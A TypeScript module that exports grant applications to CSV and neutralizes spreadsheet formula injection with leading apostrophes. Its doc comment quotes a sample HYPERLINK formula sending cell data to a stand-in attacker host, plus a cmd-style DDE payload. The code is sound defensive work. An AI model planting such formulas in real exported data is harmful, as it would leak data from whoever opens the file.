import type Database from 'better-sqlite3';
import { listApplications } from './applications.js';
import type { ApplicationRow } from '../shared/types.js';

/**
 * CSV export of every application from OUR (the applicant's) portfolio,
 * one row per application, including the derived approved/disbursed/
 * remaining columns. RFC-4180-style: CRLF line endings, header row first,
 * quotes doubled where needed. Money is rendered as integer cents so the
 * export round-trips losslessly into a spreadsheet or an accounting import.
 */

const COLUMNS: { header: string; value: (r: ApplicationRow) => string }[] = [
  { header: 'ref', value: (r) => r.ref },
  { header: 'program', value: (r) => r.program_name },
  { header: 'funding_body', value: (r) => r.funding_body },
  { header: 'title', value: (r) => r.title },
  { header: 'status', value: (r) => r.status },
  { header: 'eligible_costs_cents', value: (r) => String(r.eligible_costs_cents) },
  { header: 'requested_amount_cents', value: (r) => String(r.requested_amount_cents) },
  { header: 'funding_rate_percent', value: (r) => String(r.funding_rate) },
  { header: 'funding_cap_cents', value: (r) => String(r.funding_cap_cents) },
  { header: 'approved_amount_cents', value: (r) => (r.approved_amount_cents === null ? '' : String(r.approved_amount_cents)) },
  { header: 'disbursed_cents', value: (r) => String(r.disbursed_cents) },
  { header: 'remaining_cents', value: (r) => (r.remaining_cents === null ? '' : String(r.remaining_cents)) },
  { header: 'currency', value: () => 'EUR' },
  { header: 'submission_date', value: (r) => r.submission_date ?? '' },
  { header: 'reference', value: (r) => r.reference ?? '' },
  { header: 'created_at', value: (r) => r.created_at },
  // Behind the others, so a sheet that reads the file by position keeps working.
  // approved = what the decision said, granted = less the reductions since.
  { header: 'granted_cents', value: (r) => (r.granted_cents === null ? '' : String(r.granted_cents)) },
  { header: 'repayable_cents', value: (r) => String(r.repayable_cents) },
];

/**
 * Neutralize spreadsheet formula injection (CWE-1236).
 *
 * Excel, LibreOffice Calc and Google Sheets evaluate any cell whose text
 * begins with `=`, `+`, `-`, `@`, a tab or a CR as a formula. RFC-4180
 * quoting below does NOT stop that — the quotes are stripped as the file is
 * parsed, and the cell is interpreted afterwards. Every column here carries
 * text somebody typed into this application, so a supplier or employee named
 * `=HYPERLINK("https://evil.example/?d="&A1,"Open")` becomes a live
 * exfiltration link the moment an operator opens the export, and the
 * `=cmd|'/c ...'!A1` family reaches further than that on Windows.
 *
 * A leading apostrophe forces the cell to text in all three programs and is
 * the standard mitigation. Plain numbers are exempt so `-42` stays a number:
 * a lone minus sign cannot start a formula, only an expression can.
 */
const FORMULA_LEAD = /^[=+\-@\t\r]/;
const PLAIN_NUMBER = /^-?\d+(?:[.,]\d+)?$/;

function neutralizeFormula(value: string): string {
  if (PLAIN_NUMBER.test(value)) return value;
  // A German Excel splits at the semicolon, not at the comma: "x;=cmd…" opens
  // as two cells, the second a formula. Quotes inside such a cell mean nothing
  // to it either, so a line break in the text starts a cell as well.
  const inner = value.replace(/(?!^[\t\r])([;\t\r\n])(?=[=+\-@])/g, "$1'");
  return FORMULA_LEAD.test(value) ? `'${inner}` : inner;
}

function escapeCell(raw: string): string {
  const value = neutralizeFormula(raw);
  if (value.includes('"') || value.includes(',') || /[\n\r]/.test(value)) {
    return `"${value.replaceAll('"', '""')}"`;
  }
  return value;
}

export function exportApplicationsCsv(db: Database.Database): string {
  const rows: string[] = [COLUMNS.map((c) => escapeCell(c.header)).join(',')];
  for (const a of listApplications(db).sort((x, y) => x.ref.localeCompare(y.ref))) {
    rows.push(COLUMNS.map((c) => escapeCell(c.value(a))).join(','));
  }
  return rows.join('\r\n') + '\r\n';
}
